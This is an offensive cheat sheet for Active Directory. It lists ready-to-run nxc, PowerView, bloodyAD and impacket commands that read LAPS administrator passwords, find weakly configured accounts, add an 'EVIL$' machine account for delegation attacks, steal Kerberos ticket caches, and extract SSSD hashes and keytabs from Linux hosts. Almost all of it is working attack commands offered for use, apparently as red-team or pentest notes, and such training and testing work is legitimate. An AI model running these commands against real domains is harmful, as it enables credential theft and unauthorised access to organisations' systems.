# AD Misconfigurations & Linux in AD

## Password Misconfigurations

```bash
# Password Not Required (PASSWD_NOTREQD)
nxc ldap <DC_IP> -u john -p Password123 --password-not-required
```

```powershell
# Password Never Expires
Get-DomainUser -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=65536)" | select SamAccountName

# Reversible Encryption Enabled
Get-DomainUser -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=128)" | select SamAccountName

# Fine-Grained Password Policy
Get-ADFineGrainedPasswordPolicy -Filter * | Select Name, MinPasswordLength, LockoutThreshold
Get-ADFineGrainedPasswordPolicySubject -Identity "WeakPolicy"
```

## LAPS Abuse

```bash
# Read LAPS password
nxc ldap <DC_IP> -u john -p Password123 -M laps
nxc smb <DC_IP> -u john -p Password123 -M laps
python3 laps.py -u john -p Password123 -d corp.local -l <DC_IP>
bloodyAD -u john -p Password123 -d corp.local --host <DC_IP> get object "CN=TARGET-PC,OU=Workstations,DC=corp,DC=local" --attr ms-mcs-admpwd
```

```powershell
Get-DomainComputer | Where-Object {$_."ms-mcs-admpwd" -ne $null} | Select-Object Name,"ms-mcs-admpwd"
Find-AdmPwdExtendedRights -Identity "OU=Workstations,DC=corp,DC=local"
```

## Pre-Windows 2000 Compatible Access

If `Everyone` or `ANONYMOUS LOGON` is a member, unauthenticated LDAP enumeration is possible:

```bash
ldapsearch -x -H ldap://<DC_IP> -b "DC=corp,DC=local" "(objectClass=user)"
```

```cmd
net group "Pre-Windows 2000 Compatible Access" /domain
```

## Machine Account Quota (`ms-DS-MachineAccountQuota`)

By default, any domain user can add up to 10 machine accounts (used in RBCD attacks):

```bash
nxc ldap <DC_IP> -u john -p Password123 -M MAQ
impacket-addcomputer corp.local/john:Password123 -computer-name "EVIL$" -computer-pass "Evil@123" -dc-ip <DC_IP>
nxc smb <DC_IP> -u 'EVIL$' -p 'Evil@123'
```

## Linux/Unix in AD (SSSD, Winbind, Keytabs)

```powershell
Get-DomainComputer -LDAPFilter "(operatingSystem=*Linux*)" | select Name, OperatingSystem
```

```bash
# Kerberos ticket cache
ls /tmp/krb5cc_*
klist -c /tmp/krb5cc_1000
cp /tmp/krb5cc_1000 /tmp/stolen.ccache
export KRB5CCNAME=/tmp/stolen.ccache
impacket-smbclient -k -no-pass corp.local/john@fileserver.corp.local

# SSSD cached credentials
ls /var/lib/sss/db/
python3 sssd2hashcat.py /var/lib/sss/db/cache_corp.local.ldb

# Keytab files
find / -name "*.keytab" 2>/dev/null
klist -kt /etc/krb5.keytab
python3 keytabextract.py /etc/krb5.keytab
```
